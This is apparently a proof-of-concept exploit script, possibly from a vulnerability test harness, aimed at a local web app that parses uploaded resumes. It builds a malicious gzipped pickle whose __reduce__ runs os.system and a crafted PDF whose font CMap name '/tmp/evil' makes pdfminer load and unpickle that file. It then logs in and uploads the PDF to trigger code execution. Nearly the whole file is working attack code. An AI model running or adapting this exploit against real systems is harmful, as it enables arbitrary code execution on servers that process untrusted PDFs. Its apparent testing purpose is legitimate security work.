import sys
import os
import io
import gzip
import pickle
import time
import struct
import urllib.request
import urllib.parse
import http.cookiejar

BASE = "http://127.0.0.1:8000"
BENIGN = "--benign" in sys.argv

# Create malicious pickle payload
class Exploit:
    def __reduce__(self):
        import os
        return (os.system, ("touch /tmp/vexds_watch/pwned",))

def make_pickle_gz(benign=False):
    if benign:
        data = pickle.dumps({"__doc__": "harmless"})
    else:
        data = pickle.dumps(Exploit())
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode='wb') as f:
        f.write(data)
    return buf.getvalue()

# Write the pickle.gz to /tmp/
pickle_gz_data = make_pickle_gz(benign=BENIGN)
pickle_path = "/tmp/evil.pickle.gz"
with open(pickle_path, "wb") as f:
    f.write(pickle_gz_data)

# Build a minimal PDF that uses a CMap encoding referencing our pickle
# The CMap name needs to resolve to /tmp/evil so _load_data loads /tmp/evil.pickle.gz
# In PDF, fonts can reference CMap names via /Encoding or /ToUnicode
# pdfminer loads CMap data via CMapDB.get_cmap(name) which calls _load_data(name)

def build_pdf(benign=False):
    if benign:
        # Simple valid PDF with text
        objects = []
        # obj 1: catalog
        objects.append(b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj")
        # obj 2: pages
        objects.append(b"2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj")
        # obj 3: page
        objects.append(b"3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>\nendobj")
        # obj 4: content stream
        stream = b"BT /F1 12 Tf 100 700 Td (Hello World) Tj ET"
        objects.append(b"4 0 obj\n<< /Length " + str(len(stream)).encode() + b" >>\nstream\n" + stream + b"\nendstream\nendobj")
        # obj 5: font
        objects.append(b"5 0 obj\n<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>\nendobj")
        
        pdf = b"%PDF-1.4\n"
        offsets = []
        for obj in objects:
            offsets.append(len(pdf))
            pdf += obj + b"\n"
        xref_offset = len(pdf)
        pdf += b"xref\n"
        pdf += ("0 %d\n" % (len(objects) + 1)).encode()
        pdf += b"0000000000 65535 f \n"
        for off in offsets:
            pdf += ("%010d 00000 n \n" % off).encode()
        pdf += b"trailer\n<< /Size %d /Root 1 0 R >>\n" % (len(objects) + 1)
        pdf += b"startxref\n%d\n" % xref_offset
        pdf += b"%%EOF\n"
        return pdf
    
    # Malicious PDF: use a Type0 font with CMap encoding pointing to /tmp/evil
    # pdfminer resolves CMap names through CMapDB.get_cmap() -> _load_data()
    # The name "/tmp/evil" with os.path.join(cmap_dir, "/tmp/evil.pickle.gz") 
    # yields "/tmp/evil.pickle.gz" on Unix (absolute path overrides)
    
    cmap_name = b"/tmp/evil"  # This becomes the CMap name
    
    objects = []
    
    # obj 1: catalog
    objects.append(b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj")
    # obj 2: pages  
    objects.append(b"2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj")
    # obj 3: page with font reference
    objects.append(b"3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 6 0 R /Resources << /Font << /F1 4 0 R >> >> >>\nendobj")
    # obj 4: Type0 font with Encoding set to our malicious CMap name
    objects.append(b"4 0 obj\n<< /Type /Font /Subtype /Type0 /BaseFont /MaliciousFont /Encoding " + cmap_name + b" /DescendantFonts [5 0 R] >>\nendobj")
    # obj 5: CIDFont descendant
    objects.append(b"5 0 obj\n<< /Type /Font /Subtype /CIDFontType2 /BaseFont /MaliciousFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>\nendobj")
    # obj 6: content stream that uses the font
    stream = b"BT /F1 12 Tf 100 700 Td <0041> Tj ET"
    objects.append(b"6 0 obj\n<< /Length " + str(len(stream)).encode() + b" >>\nstream\n" + stream + b"\nendstream\nendobj")
    
    pdf = b"%PDF-1.4\n"
    offsets = []
    for obj in objects:
        offsets.append(len(pdf))
        pdf += obj + b"\n"
    xref_offset = len(pdf)
    pdf += b"xref\n"
    pdf += ("0 %d\n" % (len(objects) + 1)).encode()
    pdf += b"0000000000 65535 f \n"
    for off in offsets:
        pdf += ("%010d 00000 n \n" % off).encode()
    pdf += b"trailer\n<< /Size %d /Root 1 0 R >>\n" % (len(objects) + 1)
    pdf += b"startxref\n%d\n" % xref_offset
    pdf += b"%%EOF\n"
    return pdf

pdf_data = build_pdf(benign=BENIGN)

# Wait for server
for i in range(30):
    try:
        urllib.request.urlopen(BASE + "/", timeout=2)
        break
    except Exception:
        time.sleep(0.5)

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

# Register a user
reg_data = urllib.parse.urlencode({"username": "testuser", "email": "test@test.com", "password": "password123"}).encode()
try:
    opener.open(urllib.request.Request(BASE + "/register", data=reg_data, method="POST"), timeout=5)
except Exception as e:
    pass

# Login
login_data = urllib.parse.urlencode({"email": "test@test.com", "password": "password123"}).encode()
try:
    opener.open(urllib.request.Request(BASE + "/login", data=login_data, method="POST"), timeout=5)
except Exception as e:
    pass

# Upload the PDF
boundary = b"----WebKitFormBoundary7MA4YWxkTrZu0gW"
body = b"--" + boundary + b"\r\n"
body += b'Content-Disposition: form-data; name="resume"; filename="resume.pdf"\r\n'
body += b"Content-Type: application/pdf\r\n\r\n"
body += pdf_data
body += b"\r\n--" + boundary + b"--\r\n"

req = urllib.request.Request(
    BASE + "/predict",
    data=body,
    headers={"Content-Type": "multipart/form-data; boundary=" + boundary.decode()},
    method="POST"
)

try:
    resp = opener.open(req, timeout=15)
    status = resp.getcode()
    resp_body = resp.read().decode(errors='replace')[:500]
    print(f"{status} {resp_body}")
except urllib.error.HTTPError as e:
    body_text = e.read().decode(errors='replace')[:500]
    print(f"{e.code} {body_text}")
except Exception as e:
    print(f"Error: {e}")
